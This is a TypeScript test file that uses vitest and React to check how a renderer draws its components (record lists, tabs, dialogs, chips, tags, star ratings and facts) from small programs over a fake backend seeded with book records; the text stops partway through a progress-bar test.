import { SubstrateClient } from "@substrate/client"
import { act, createElement } from "react"
import { createRoot, type Root } from "react-dom/client"
import {
  afterEach,
  beforeAll,
  beforeEach,
  describe,
  expect,
  it,
  vi,
} from "vitest"
// eslint-disable-next-line no-restricted-imports -- apps-web does not depend on @substrate/testing, and adding it would change the lockfile
import { FakeSubstrate, until } from "../../../../kit/web/testing/src/index"
import { AppRenderer } from "./AppRenderer"
import { Notice } from "./components/Notice"
import { KIND_KIND } from "./declarations"
import { loadLibrary } from "./libraries"
import { createToolProvider } from "./tools"

// Substrate Apps' own components, drawn by the renderer from a program as
// a builder writes one, over a fake substrate.

const BOOK = "~/scratch/book"

let fake: FakeSubstrate
let client: SubstrateClient
let host: HTMLDivElement
// A sheet is drawn in the page's body, outside the renderer's own element,
// so what is drawn is looked for in the page.
const page = document.body
let root: Root

;(
  globalThis as { IS_REACT_ACT_ENVIRONMENT?: boolean }
).IS_REACT_ACT_ENVIRONMENT = true

beforeAll(async () => {
  await loadLibrary("openui-intelligent")
}, 30_000)

beforeEach(() => {
  fake = new FakeSubstrate()
  vi.stubGlobal("fetch", fake.fetch)
  vi.stubGlobal(
    "matchMedia",
    (query: string) =>
      ({
        matches: false,
        media: query,
        addEventListener() {},
        removeEventListener() {},
        addListener() {},
        removeListener() {},
      }) as unknown as MediaQueryList
  )
  vi.stubGlobal(
    "ResizeObserver",
    class {
      observe() {}
      unobserve() {}
      disconnect() {}
    }
  )
  client = new SubstrateClient(fake.origin, "tok")
  fake.seed(KIND_KIND, BOOK, {
    properties: {
      name: { type: "string" },
      author: { type: "string" },
      cover: { type: "url" },
      rating: { type: "int" },
    },
  })
  fake.seed(BOOK, "b1", {
    name: "Piranesi",
    author: "Susanna Clarke",
    cover: "https://covers.example.com/piranesi.jpg",
    rating: 3,
  })
  fake.seed(BOOK, "b2", { name: "Kindred", author: "Octavia E. Butler" })
  host = document.createElement("div")
  document.body.append(host)
  root = createRoot(host)
})

afterEach(async () => {
  await act(async () => root.unmount())
  host.remove()
  vi.unstubAllGlobals()
})

async function draw(program: string) {
  await act(async () => {
    root.render(
      <AppRenderer
        program={program}
        toolProvider={createToolProvider(client)}
      />
    )
  })
}

async function waitFor(check: () => boolean, what: string) {
  await act(async () => {
    await until(check, 3000, what)
  })
}

const text = () => page.textContent ?? ""
const all = <T extends Element>(selector: string) => [
  ...page.querySelectorAll<T>(selector),
]
const named = (role: string, name: string) =>
  all<HTMLElement>(`[role="${role}"], button`).find(
    (el) =>
      (el.getAttribute("role") === role || role === "button") &&
      (el.textContent?.trim() === name ||
        el.getAttribute("aria-label") === name)
  )!

const BOOKS = `books = Query("list_records", {kind: "${BOOK}", orderBy: "name"}, {rows: [], count: 0})`

describe("Records", () => {
  it("lists each record as a row, with what leads and trails it, and runs a row's action", async () => {
    await draw(`root = Col([list, Text("open: " + $id)])
$id = "none"
${BOOKS}
list = Records(@Each(books.rows, "b", RecordItem(b.name, b.author, [Icon("book-open")], b.rating == null ? "Unrated" : [Rating(b.rating)], @Set($id, b.id))))
`)
    await waitFor(() => text().includes("Piranesi"), "the rows")
    const rows = all<HTMLLIElement>(".sa-records > .sa-record")
    const row = (title: string) =>
      rows.find(
        (r) => r.querySelector(".sa-record-title")?.textContent === title
      )!
    expect(rows).toHaveLength(2)
    const kindred = row("Kindred")
    expect(kindred.querySelector(".sa-record-subtitle")?.textContent).toBe(
      "Octavia E. Butler"
    )
    expect(kindred.querySelector(".sa-record-trailing")?.textContent).toBe(
      "Unrated"
    )
    // Three of five stars for the book rated three.
    const piranesi = row("Piranesi")
    expect(piranesi.querySelectorAll(".sa-star-on")).toHaveLength(3)
    expect(piranesi.querySelectorAll(".sa-star")).toHaveLength(5)
    expect(page.querySelector(".sa-records-grid")).toBeNull()

    await act(async () => piranesi.querySelector("button")!.click())
    await waitFor(() => text().includes("open: b1"), "the row's action")
  })

  it("draws tiles for a grid, and a row with no action is no button", async () => {
    await draw(`root = Col([list])
${BOOKS}
list = Records(@Each(books.rows, "b", RecordItem(b.name, b.author)), "grid", 4)
`)
    await waitFor(() => text().includes("Piranesi"), "the tiles")
    const grid = page.querySelector<HTMLElement>(".sa-records-grid")!
    expect(grid.style.getPropertyValue("--sa-columns")).toBe("4")
    // Asked for four across, a tile may be drawn smaller than one of the
    // three a wall has when nothing is said.
    expect(grid.style.getPropertyValue("--sa-tile")).toBe("72px")
    expect(grid.querySelectorAll("button")).toHaveLength(0)
  })

  it("keeps a tile wide enough for its words unless more across are asked for", async () => {
    await draw(`root = Col([list])
${BOOKS}
list = Records(@Each(books.rows, "b", RecordItem(b.name, b.author)), "grid")
`)
    await waitFor(() => text().includes("Piranesi"), "the tiles")
    const grid = page.querySelector<HTMLElement>(".sa-records-grid")!
    expect(grid.style.getPropertyValue("--sa-tile")).toBe("92px")
  })

  it("lets a row with an action trail with a button of its own, and draws a number", async () => {
    await draw(`root = Col([list, Text("hit: " + $hit)])
$hit = "nothing"
${BOOKS}
list = Records(@Each(books.rows, "b", RecordItem(b.name, b.author, null, b.rating == null ? [IconButton("trash-2", @Set($hit, "its button"), "Remove", "ghost")] : b.rating, @Set($hit, "the row"))))
`)
    await waitFor(() => text().includes("Piranesi"), "the rows")
    // No button inside a button: the row's is its words alone.
    expect(page.querySelector("button button")).toBeNull()
    const rows = all<HTMLLIElement>(".sa-record")
    const kindred = rows.find((r) => r.textContent?.includes("Kindred"))!
    const piranesi = rows.find((r) => r.textContent?.includes("Piranesi"))!
    expect(piranesi.querySelector(".sa-record-trailing")?.textContent).toBe("3")
    const tap = kindred.querySelector<HTMLButtonElement>(".sa-record-tap")!
    expect(tap.textContent).toBe("KindredOctavia E. Butler")
    expect(tap.closest(".sa-record-tappable")).not.toBeNull()

    await act(async () =>
      kindred.querySelector<HTMLButtonElement>('[aria-label="Remove"]')!.click()
    )
    await waitFor(() => text().includes("hit: its button"), "the button")
    await act(async () => tap.click())
    await waitFor(() => text().includes("hit: the row"), "the row's action")
  })
})

describe("Tabs", () => {
  const PROGRAM = `root = Col([tabs, Text("on: " + $screen)])
$screen = "Library"
tabs = Tabs([Tab("Library", [Text("the shelf")], "library"), Tab("Reading", [Text("the open book")], "book-open", 2)], $screen, "bar")
`
  it("shows one tab at a time and keeps the open one's label in its $variable", async () => {
    await draw(PROGRAM)
    expect(text()).toContain("the shelf")
    expect(text()).not.toContain("the open book")
    const tabs = all<HTMLButtonElement>('[role="tab"]')
    expect(tabs.map((t) => t.getAttribute("aria-selected"))).toEqual([
      "true",
      "false",
    ])
    expect(tabs[1].querySelector(".sa-tab-badge")?.textContent).toBe("2")
    // Drawn at a phone's width, the bar floats in the renderer's dock and
    // not above its screens.
    expect(page.querySelector(".sa-dock > .sa-tabbar-docked")).not.toBeNull()
    expect(page.querySelector(".sa-tabs-bar .sa-tabbar")).toBeNull()

    await act(async () => tabs[1].click())
    expect(text()).toContain("the open book")
    expect(text()).not.toContain("the shelf")
    expect(text()).toContain("on: Reading")
  })

  it("keeps its own place where no $variable is given", async () => {
    await draw(
      `root = Col([Tabs([Tab("One", [Text("first")]), Tab("Two", [Text("second")])])])\n`
    )
    expect(page.querySelector(".sa-tabs-line")).not.toBeNull()
    await act(async () => named("tab", "Two").click())
    expect(text()).toContain("second")
    expect(text()).not.toContain("first")
  })
})

describe("Tabs, by where and how they are drawn", () => {
  it("keeps a bar above its screens when drawn as wide as a desk", async () => {
    const rect = vi
      .spyOn(HTMLElement.prototype, "getBoundingClientRect")
      .mockReturnValue({ width: 820 } as DOMRect)
    try {
      await draw(`root = Col([tabs])
$screen = "Library"
tabs = Tabs([Tab("Library", [Text("the shelf")], "library"), Tab("Reading", [Text("the open book")], "book-open")], $screen, "bar")
`)
      const bar = page.querySelector(".sa-tabs-bar > .sa-tabbar")
      expect(bar).not.toBeNull()
      expect(bar?.classList.contains("sa-tabbar-docked")).toBe(false)
      expect(page.querySelector(".sa-dock")?.childElementCount).toBe(0)
    } finally {
      rect.mockRestore()
    }
  })

  it("draws pills as one track whose marker follows the open tab", async () => {
    await draw(`root = Col([Tabs([Tab("Reading now", [Text("two open")]), Tab("Finished", [Text("sixteen read")]), Tab("Given up", [Text("one")])], $shelf, "pill"), Text("shelf: " + $shelf)])
$shelf = "Reading now"
`)
    const track = page.querySelector<HTMLElement>(
      ".sa-tabs-pill > .sa-tabpills"
    )!
    expect(track.getAttribute("role")).toBe("tablist")
    expect(track.style.getPropertyValue("--sa-count")).toBe("3")
    expect(track.style.getPropertyValue("--sa-at")).toBe("0")
    // In the screen it splits, never in the dock.
    expect(page.querySelector(".sa-dock")?.childElementCount).toBe(0)

    await act(async () => named("tab", "Finished").click())
    expect(text()).toContain("sixteen read")
    expect(text()).not.toContain("two open")
    expect(text()).toContain("shelf: Finished")
    expect(track.style.getPropertyValue("--sa-at")).toBe("1")
  })
})

describe("Tabs, by the keyboard", () => {
  const PROGRAM = `root = Col([Tabs([Tab("One", [Text("first")]), Tab("Two words", [Text("second")]), Tab("Three", [Text("third")])], $at, "pill"), Text("at: " + $at)])
$at = "One"
`
  const press = (key: string) =>
    act(async () => {
      host
        .querySelector('[role="tablist"]')!
        .dispatchEvent(new KeyboardEvent("keydown", { key, bubbles: true }))
    })

  it("moves with the arrows, round the ends, and to the ends with Home and End", async () => {
    await draw(PROGRAM)
    await press("ArrowRight")
    expect(text()).toContain("at: Two words")
    expect(document.activeElement?.textContent).toBe("Two words")
    await press("End")
    expect(text()).toContain("at: Three")
    await press("ArrowRight")
    expect(text()).toContain("at: One")
    await press("ArrowLeft")
    expect(text()).toContain("at: Three")
    await press("Home")
    expect(text()).toContain("at: One")
    // One stop for Tab: the open tab.
    expect(all<HTMLElement>('[role="tab"]').map((t) => t.tabIndex)).toEqual([
      0, -1, -1,
    ])
  })

  it("moves the other way where text runs right to left", async () => {
    await draw(PROGRAM)
    page.querySelector<HTMLElement>('[role="tablist"]')!.style.direction = "rtl"
    await press("ArrowLeft")
    expect(text()).toContain("at: Two words")
  })

  it("puts the marker where the open tab was laid out, whatever its width", async () => {
    vi.spyOn(HTMLElement.prototype, "offsetLeft", "get").mockImplementation(
      function (this: HTMLElement) {
        return this.textContent === "Two words" ? 48 : 3
      }
    )
    vi.spyOn(HTMLElement.prototype, "offsetWidth", "get").mockImplementation(
      function (this: HTMLElement) {
        return this.textContent === "Two words" ? 96 : 45
      }
    )
    await draw(PROGRAM)
    const track = page.querySelector<HTMLElement>(".sa-tabpills")!
    expect(track.style.getPropertyValue("--sa-x")).toBe("3px")
    expect(track.style.getPropertyValue("--sa-w")).toBe("45px")
    await act(async () => named("tab", "Two words").click())
    expect(track.style.getPropertyValue("--sa-x")).toBe("48px")
    expect(track.style.getPropertyValue("--sa-w")).toBe("96px")
    // What a crowded track leaves each label at least: a short one whole.
    expect(
      all<HTMLElement>('[role="tab"]').map((t) =>
        t.style.getPropertyValue("--sa-len")
      )
    ).toEqual(["3", "5", "5"])
  })
})

describe("Tabs, by what a keyboard and the dock are given", () => {
  it("makes a panel of words alone a stop for Tab, and no other", async () => {
    await draw(`root = Col([Tabs([Tab("Words", [Text("only words")]), Tab("Buttons", [Button("Press", @Set($n, 1))])], $at, "pill")])
$at = "Words"
$n = 0
`)
    const panel = () => page.querySelector<HTMLElement>('[role="tabpanel"]')!
    expect(panel().getAttribute("tabindex")).toBe("0")
    await act(async () => named("tab", "Buttons").click())
    expect(panel().hasAttribute("tabindex")).toBe(false)
  })

  it("docks one bar: a second, written in a screen of the first, stays where it is written", async () => {
    await draw(`root = Col([Tabs([Tab("Home", [inner], "home"), Tab("More", [Text("more")], "plus")], $screen, "bar")])
$screen = "Home"
$part = "One"
inner = Tabs([Tab("One", [Text("first part")], "circle"), Tab("Two", [Text("second part")], "square")], $part, "bar")
`)
    expect(all(".sa-dock > .sa-tabbar-docked")).toHaveLength(1)
    const inner = page.querySelector(".sa-tabpanel .sa-tabbar")!
    expect(inner.classList.contains("sa-tabbar-docked")).toBe(false)
    expect(inner.textContent).toBe("OneTwo")
  })

  it("moves a bar out of the dock when the renderer grows as wide as a desk", async () => {
    const watching: (() => void)[] = []
    vi.stubGlobal(
      "ResizeObserver",
      class {
        constructor(private readonly heard: () => void) {
          watching.push(() => this.heard())
        }
        observe() {}
        unobserve() {}
        disconnect() {}
      }
    )
    await draw(`root = Col([Tabs([Tab("Home", [Text("home")], "home"), Tab("More", [Text("more")], "plus")], $screen, "bar")])
$screen = "Home"
`)
    expect(all(".sa-dock > .sa-tabbar-docked")).toHaveLength(1)
    vi.spyOn(Element.prototype, "getBoundingClientRect").mockReturnValue({
      width: 820,
      height: 600,
      top: 0,
      left: 0,
      right: 820,
      bottom: 600,
      x: 0,
      y: 0,
      toJSON: () => ({}),
    })
    await act(async () => {
      for (const heard of watching) heard()
    })
    expect(all(".sa-dock > .sa-tabbar-docked")).toHaveLength(0)
    expect(all(".sa-tabs > .sa-tabbar")).toHaveLength(1)
  })
})

describe("Popover", () => {
  it("names its trigger for what its panel holds, where the panel says", async () => {
    await draw(`root = Col([Popover([Icon("arrow-up-down")], [RadioGroup($sort, ["title", "author"], "Sort by", "list")]), Popover([Icon("tag")], [Col([Text("Pick one"), RadioGroup($tag, ["all", "fantasy"], "Tag", "list"), Button("Edit tags", @Set($tag, "all"))], 2)]), Popover([Icon("info")], "Plain words")])
$sort = "title"
$tag = "all"
`)
    const triggers = all<HTMLElement>(".openui-intelligent-popover-trigger")
    expect(triggers).toHaveLength(3)
    expect(triggers[0].getAttribute("aria-label")).toBe("Sort by")
    expect(triggers[0].title).toBe("Sort by")
    // A control laid out in a Col is still the panel's.
    expect(triggers[1].getAttribute("aria-label")).toBe("Tag")
    // A panel of words has no name to give: the kit's own stands.
    expect(triggers[2].getAttribute("aria-label")).toBe("Show details")
  })
})

describe("Island", () => {
  it("groups its controls where it is written, and they still act", async () => {
    await draw(`root = Col([Row([Title("Books"), Island([IconButton("arrow-up-down", @Set($sort, "author"), "Sort"), IconButton("list", @Set($sort, "title"), "List")])]), Text("sort: " + $sort)])
$sort = "title"
`)
    const island = page.querySelector<HTMLElement>(".sa-app-body .sa-island")!
    expect(island.getAttribute("role")).toBe("group")
    expect(island.hasAttribute("data-float")).toBe(false)
    expect(island.querySelectorAll("button")).toHaveLength(2)
    expect(page.querySelector(".sa-dock")?.childElementCount).toBe(0)
    await act(async () => named("button", "Sort").click())
    expect(text()).toContain("sort: author")
  })

  it("floats in the dock beside a phone's bar, wherever it was written", async () => {
    await draw(`root = Col([tabs, Text("form: " + $form)])
$screen = "Library"
$form = "shut"
tabs = Tabs([Tab("Library", [Text("the shelf"), add], "library"), Tab("Numbers", [Text("the count")], "chart-pie")], $screen, "bar")
add = Island([IconButton("plus", @Set($form, "open"), "Add a book", "solid")], "bottom-end")
`)
    const dock = page.querySelector<HTMLElement>("[data-app-dock]")!
    expect(
      [...dock.children].map(
        (el) => el.getAttribute("role") + ":" + el.getAttribute("data-float")
      )
    ).toEqual(["tablist:null", "group:bottom-end"])
    expect(page.querySelector(".sa-app-body .sa-island")).toBeNull()
    await act(async () => named("button", "Add a book").click())
    expect(text()).toContain("form: open")

    // It belongs to the screen it was written in, and leaves with it.
    await act(async () => named("tab", "Numbers").click())
    expect(dock.querySelector(".sa-island")).toBeNull()
    expect(dock.querySelector(".sa-tabbar")).not.toBeNull()
  })

  it("stays in a sheet it was written in, and draws nothing when empty", async () => {
    await draw(`root = Col([sheet, Island([]), Island([null], "bottom")])
$open = true
sheet = Dialog("Edit", $open, [Text("the form"), Island([Button("Save", @Set($open, false), "solid")], "bottom")])
`)
    const inSheet = page.querySelector<HTMLElement>(".sa-dialog .sa-island")!
    expect(inSheet.getAttribute("data-float")).toBe("bottom")
    expect(all(".sa-island")).toHaveLength(1)
    expect(page.querySelector("[data-app-dock]")?.childElementCount).toBe(0)
  })
})

describe("Chips", () => {
  it("is one row of choices with their counts, and sets its $variable to the one tapped", async () => {
    await draw(`root = Col([Chips($status, [{value: "all", label: "All", count: 21}, {value: "read", label: "Read", count: 16}, "Lent"]), Text("status: " + $status)])
$status = "all"
`)
    const chips = all<HTMLButtonElement>(".sa-chips > .sa-chip")
    expect(chips.map((c) => c.textContent)).toEqual(["All21", "Read16", "Lent"])
    expect(chips.map((c) => c.getAttribute("aria-checked"))).toEqual([
      "true",
      "false",
      "false",
    ])
    await act(async () => chips[1].click())
    expect(text()).toContain("status: read")
    expect(all(".sa-chip").map((c) => c.getAttribute("aria-checked"))).toEqual([
      "false",
      "true",
      "false",
    ])
    // A bare string is its own value.
    await act(async () => all<HTMLButtonElement>(".sa-chip")[2].click())
    expect(text()).toContain("status: Lent")
  })

  it("is a group of radios by the keyboard: one stop, and the arrows choose", async () => {
    await draw(`root = Col([Chips($status, ["all", "read", "lent"]), Text("status: " + $status)])
$status = "all"
`)
    const group = page.querySelector<HTMLElement>(".sa-chips")!
    expect(group.getAttribute("role")).toBe("radiogroup")
    expect(group.getAttribute("aria-label")).toBe("Filter")
    const stops = () => all<HTMLElement>(".sa-chip").map((c) => c.tabIndex)
    expect(stops()).toEqual([0, -1, -1])
    const press = (key: string) =>
      act(async () => {
        group.dispatchEvent(
          new KeyboardEvent("keydown", { key, bubbles: true })
        )
      })
    await press("ArrowRight")
    expect(text()).toContain("status: read")
    expect(stops()).toEqual([-1, 0, -1])
    expect(document.activeElement?.textContent).toBe("read")
    await press("End")
    expect(text()).toContain("status: lent")
    await press("ArrowDown")
    expect(text()).toContain("status: all")
  })

  it("stops on its first choice while none is chosen", async () => {
    await draw(`root = Col([Chips($status, ["all", "read"])])
$status = "something else"
`)
    expect(all<HTMLElement>(".sa-chip").map((c) => c.tabIndex)).toEqual([0, -1])
  })
})

describe("Dialog", () => {
  it("draws its children only while its $variable is true, and its close button sets it false", async () => {
    await draw(`root = Col([Button("Open", @Set($open, true)), sheet, Text($open ? "is open" : "is closed")])
$open = false
sheet = Dialog("One book", $open, [Text("its details")], "sm")
`)
    expect(text()).not.toContain("its details")
    expect(text()).toContain("is closed")
    await act(async () => named("button", "Open").click())
    expect(text()).toContain("its details")
    expect(page.querySelector(".sa-dialog-title")?.textContent).toBe("One book")
    expect(page.querySelector(".sa-dialog-sm")).not.toBeNull()

    await act(async () => named("button", "Close").click())
    expect(text()).not.toContain("its details")
    expect(text()).toContain("is closed")
  })

  const ONE_SHEET = `root = Col([Button("Open", @Set($open, true)), sheet])
$open = false
sheet = Dialog("One book", $open, [Text("its details")])
`
  const escape = () =>
    act(async () => {
      document.dispatchEvent(
        new KeyboardEvent("keydown", {
          key: "Escape",
          bubbles: true,
          cancelable: true,
        })
      )
    })

  it("is drawn in the page's body, holds the rest of the page inert while open, and gives the focus back", async () => {
    // Something else already made this inert: the sheet leaves it so.
    const theirs = document.createElement("div")
    theirs.setAttribute("inert", "")
    document.body.append(theirs)
    await draw(ONE_SHEET)
    const opener = named("button", "Open")
    opener.focus()
    await act(async () => opener.click())

    const layer = page.querySelector<HTMLElement>(".sa-dialog")!
    expect(layer.parentElement).toBe(document.body)
    expect(host.contains(layer)).toBe(false)
    expect(layer.getAttribute("aria-modal")).toBe("true")
    expect(layer.hasAttribute("open")).toBe(true)
    expect(host.hasAttribute("inert")).toBe(true)
    expect(layer.hasAttribute("inert")).toBe(false)
    expect(document.activeElement).toBe(page.querySelector(".sa-dialog-sheet"))
    // A menu, a calendar or a panel that a control in the sheet opens is
    // put in the body afterwards, and is not held.
    const menu = document.createElement("div")
    document.body.append(menu)
    expect(menu.hasAttribute("inert")).toBe(false)
    menu.remove()

    await act(async () => named("button", "Close").click())
    expect(page.querySelector(".sa-dialog")).toBeNull()
    expect(host.hasAttribute("inert")).toBe(false)
    expect(theirs.hasAttribute("inert")).toBe(true)
    expect(document.activeElement).toBe(opener)
    theirs.remove()
  })

  it("closes on Escape, unless something it opened is drawn over it", async () => {
    await draw(ONE_SHEET)
    await act(async () => named("button", "Open").click())
    // A menu opened from the sheet: drawn in the body after it. Escape is
    // the menu's, and the sheet stays.
    const menu = document.createElement("div")
    menu.getClientRects = () => [{}] as unknown as DOMRectList
    document.body.append(menu)
    const pressed = vi.fn()
    document.body.addEventListener("mousedown", pressed)
    await escape()
    expect(text()).toContain("its details")
    // A menu that did not close on the key is given a press outside it,
    // which is what OpenUI's calendar closes on.
    await act(async () => {
      await new Promise((done) => setTimeout(done, 5))
    })
    expect(pressed).toHaveBeenCalledTimes(1)
    document.body.removeEventListener("mousedown", pressed)
    menu.remove()
    await escape()
    expect(text()).not.toContain("its details")
    expect(host.hasAttribute("inert")).toBe(false)
  })

  it("holds the page until the last of two sheets is closed", async () => {
    await draw(`root = Col([first, second])
$one = true
$two = false
first = Dialog("First", $one, [Button("Open the second", @Set($two, true))])
second = Dialog("Second", $two, [Text("the second sheet")])
`)
    const layers = () => all<HTMLElement>(".sa-dialog")
    expect(layers()).toHaveLength(1)
    await act(async () => named("button", "Open the second").click())
    expect(layers()).toHaveLength(2)
    const [one, two] = layers()
    expect(one.hasAttribute("inert")).toBe(true)
    expect(two.hasAttribute("inert")).toBe(false)
    expect(host.hasAttribute("inert")).toBe(true)
    // Escape is the last opened sheet's alone.
    two.getClientRects = () => [{}] as unknown as DOMRectList
    await escape()
    expect(layers()).toEqual([one])
    expect(one.hasAttribute("inert")).toBe(false)
    expect(host.hasAttribute("inert")).toBe(true)
    await escape()
    expect(layers()).toHaveLength(0)
    expect(host.hasAttribute("inert")).toBe(false)
  })

  it("says a refused write in the open sheet, which covers the dock, and keeps the sheet open", async () => {
    await draw(`root = Col([sheet])
$open = true
save = Mutation("update_record", {kind: "${BOOK}", id: "gone", properties: {name: "x"}})
sheet = Dialog("One book", $open, [Button("Save", Action([@Run(save), @Set($open, false)]))])
`)
    await act(async () => named("button", "Save").click())
    await waitFor(
      () => page.querySelector(".sa-dialog .sa-dialog-refusal") !== null,
      "the refusal in the sheet"
    )
    const said = page.querySelector(".sa-dialog .sa-dialog-refusal")!
    expect(said.getAttribute("role")).toBe("alert")
    expect(said.textContent).toContain("That change wasn't saved")
    expect(said.textContent).toContain("~/scratch/book/gone not found")
    // The step after the refused write was skipped.
    expect(page.querySelector(".sa-dialog-sheet")).not.toBeNull()
    // And the dock says it too, for when the sheet is closed.
    expect(
      page.querySelector('.sa-dock > [data-app-notice="mutation"]')
    ).not.toBeNull()

    await act(async () =>
      said.querySelector<HTMLButtonElement>(".sa-notice-dismiss")!.click()
    )
    expect(page.querySelector('[data-app-notice="mutation"]')).toBeNull()
  })

  it("leaves its own notice out where the program draws the server's words itself", async () => {
    // As a program written before the renderer said refusals did.
    await draw(`root = Col([sheet])
$open = true
save = Mutation("update_record", {kind: "${BOOK}", id: "gone", properties: {name: "x"}})
sheet = Dialog("One book", $open, [save.status == "error" ? Notice("Not saved", save.error, "danger") : null, Button("Save", @Run(save))])
`)
    await act(async () => named("button", "Save").click())
    await waitFor(
      () => page.querySelector(".sa-dialog .sa-dialog-refusal") !== null,
      "the refusal"
    )
    await waitFor(() => text().includes("Not saved"), "the program's notice")
    const own = page.querySelector<HTMLElement>(
      ".sa-dialog .sa-dialog-refusal"
    )!
    expect(own.hidden).toBe(true)
    expect(
      all(".sa-dialog .sa-notice-danger").filter(
        (n) => !(n as HTMLElement).hidden
      )
    ).toHaveLength(1)
  })
})

describe("Tags", () => {
  const PROGRAM = `root = Col([Tags($tags, "Tags", [["fantasy", "classic"], "history", null, ["Fantasy"]], "Add a tag"), Text("held: " + @Join($tags, "|") + " (" + @Count($tags) + ")")])
$tags = ["classic"]
`
  const field = () => page.querySelector<HTMLInputElement>(".sa-tags-input")!
  const type = (value: string) =>
    act(async () => {
      Object.getOwnPropertyDescriptor(
        HTMLInputElement.prototype,
        "value"
      )!.set!.call(field(), value)
      field().dispatchEvent(new Event("input", { bubbles: true }))
    })
  const press = (key: string) =>
    act(async () => {
      field().dispatchEvent(
        new KeyboardEvent("keydown", { key, bubbles: true, cancelable: true })
      )
    })
  const chosen = () => all(".sa-tag-text").map((t) => t.textContent)
  const offered = () => all(".sa-tag-offer").map((t) => t.textContent)

  it("holds a list: Enter and a comma add, Backspace takes the last away", async () => {
    await draw(PROGRAM)
    expect(chosen()).toEqual(["classic"])
    expect(page.querySelector("label")?.textContent).toBe("Tags")
    await type("  Science   fiction ")
    await press("Enter")
    expect(chosen()).toEqual(["classic", "Science fiction"])
    expect(text()).toContain("held: classic|Science fiction (2)")
    expect(field().value).toBe("")
    // A comma, as a phone's keyboard gives it: in what is typed.
    await type("essays, ")
    expect(chosen()).toEqual(["classic", "Science fiction", "essays"])
    // The same value in other capitals is the same value.
    await type("CLASSIC")
    await press("Enter")
    expect(chosen()).toHaveLength(3)
    await press("Backspace")
    expect(chosen()).toEqual(["classic", "Science fiction"])
    await act(async () =>
      host
        .querySelector<HTMLButtonElement>('[aria-label="Remove classic"]')!
        .click()
    )
    expect(text()).toContain("held: Science fiction (1)")
  })

  it("offers other records' values, once each and less what is chosen, and narrows them as a person types", async () => {
    await draw(PROGRAM)
    expect(offered()).toEqual(["fantasy", "history"])
    await type("his")
    expect(offered()).toEqual(["history"])
    await act(async () => all<HTMLButtonElement>(".sa-tag-offer")[0].click())
    expect(chosen()).toEqual(["classic", "history"])
    expect(offered()).toEqual(["fantasy"])
  })

  it("keeps what was typed and not entered when the field is left", async () => {
    await draw(PROGRAM)
    await type("poetry")
    await act(async () => {
      field().dispatchEvent(new FocusEvent("focusout", { bubbles: true }))
    })
    expect(chosen()).toEqual(["classic", "poetry"])
  })

  it("reads text with commas, as a kind with no repeated property keeps several", async () => {
    await draw(`root = Col([Tags($tags)])
$tags = "history, popular science"
`)
    expect(chosen()).toEqual(["history", "popular science"])
  })
})

describe("Rating", () => {
  it("sets its $variable on a tap, then runs its action, and a tap on its own star clears it", async () => {
    await draw(`root = Col([Rating($stars, 5, Action([@Run(rate)])), Text("stars: " + $stars)])
$stars = 3
rate = Mutation("update_record", {kind: "${BOOK}", id: "b1", properties: {rating: $stars == 0 ? null : $stars}})
`)
    const stars = all<HTMLButtonElement>('[role="radio"]')
    expect(stars).toHaveLength(5)
    expect(stars.map((s) => s.getAttribute("aria-checked"))).toEqual([
      "false",
      "false",
      "true",
      "false",
      "false",
    ])
    await act(async () => stars[4].click())
    await waitFor(
      () => fake.live(BOOK, "b1")?.properties.rating === 5,
      "the rating to be saved"
    )
    expect(text()).toContain("stars: 5")
    expect(all(".sa-star-on")).toHaveLength(5)

    await act(async () => all<HTMLButtonElement>('[role="radio"]')[4].click())
    await waitFor(() => text().includes("stars: 0"), "the rating to clear")
    await waitFor(
      () => fake.live(BOOK, "b1")?.properties.rating == null,
      "the cleared rating to be saved"
    )
  })

  it("is set by the arrows, cleared by Backspace, and is one stop for Tab", async () => {
    await draw(`root = Col([Rating($stars, 5, @Run(rate)), Text("stars: " + $stars)])
$stars = 3
rate = Mutation("update_record", {kind: "${BOOK}", id: "b1", properties: {rating: $stars == 0 ? null : $stars}})
`)
    const group = page.querySelector<HTMLElement>(".sa-rating")!
    const stops = () =>
      all<HTMLElement>('[role="radio"]').map((s) => s.tabIndex)
    expect(stops()).toEqual([-1, -1, 0, -1, -1])
    const press = (key: string) =>
      act(async () => {
        group.dispatchEvent(
          new KeyboardEvent("keydown", { key, bubbles: true })
        )
      })
    await press("ArrowRight")
    await waitFor(
      () => fake.live(BOOK, "b1")?.properties.rating === 4,
      "four stars to be saved"
    )
    expect(text()).toContain("stars: 4")
    expect(stops()).toEqual([-1, -1, -1, 0, -1])
    await press("Backspace")
    await waitFor(() => text().includes("stars: 0"), "the rating to clear")
    // With none chosen, Tab still has a star to stop on.
    expect(stops()).toEqual([0, -1, -1, -1, -1])
  })
})

describe("Facts, Notice and Empty", () => {
  it("leave out a fact with no value, and say what a notice and an empty list say", async () => {
    await draw(`root = Col([facts, Notice("Not saved", "name: book requires a value", "danger"), Empty("No books yet", "Add the first one.", "book-open", [Button("Add a book", @Set($n, 1))])])
$n = 0
book = Query("get_record", {kind: "${BOOK}", id: "b2"}, null)
facts = book == null ? null : Facts([{label: "Author", value: book.author}, {label: "Rating", value: book.rating}, {label: "Cover", value: ""}, {label: "Stars", value: [Badge("none yet")]}])
`)
    await waitFor(() => text().includes("Octavia E. Butler"), "the facts")
    expect(all(".sa-fact dt").map((dt) => dt.textContent)).toEqual([
      "Author",
      "Stars",
    ])
    const notice = page.querySelector(".sa-notice-danger")!
    expect(notice.getAttribute("role")).toBe("alert")
    expect(notice.textContent).toContain("name: book requires a value")
    const empty = page.querySelector(".sa-empty")!
    expect(empty.textContent).toContain("No books yet")
    expect(empty.querySelector("button")?.textContent).toContain("Add a book")
  })
})

describe("Facts, by what a value is", () => {
  it("reads a yes or no, several values and a record referred to, and leaves out what has no words", async () => {
    await draw(`root = Col([Facts([{label: "Signed", value: true}, {label: "Lent", value: false}, {label: "Tags", value: ["history", "science"]}, {label: "Lent to", value: {ref: "x/y/z/1", title: "Ada Lovelace"}}, {label: "Shelf", value: {ref: "x/y/z/2"}}, {label: "Copies", value: 0}])])
`)
    expect(
      all(".sa-fact").map(
        (f) =>
          `${f.querySelector("dt")?.textContent}: ${f.querySelector("dd")?.textContent}`
      )
    ).toEqual([
      "Signed: Yes",
      "Lent: No",
      "Tags: history, science",
      "Lent to: Ada Lovelace",
      "Copies: 0",
    ])
  })
})

describe("Progress", () => {
  it("draws a share of a whole as a bar, with its label and percentage", async () => {
    await draw(`root = Col([Progress(120, 300, "Page 120 of 300")])
`)
    const bar = page.querySelector<HTMLElement>('[role="progressbar"]')!
    expect(bar.getAttribute("aria-valuenow")).toBe("120")
    expect(bar.getAttribute("aria-valuemax")).toBe("300")
    expect(bar.getAttribute("aria-label")).toBe("Page 120 of 300")
    expect(
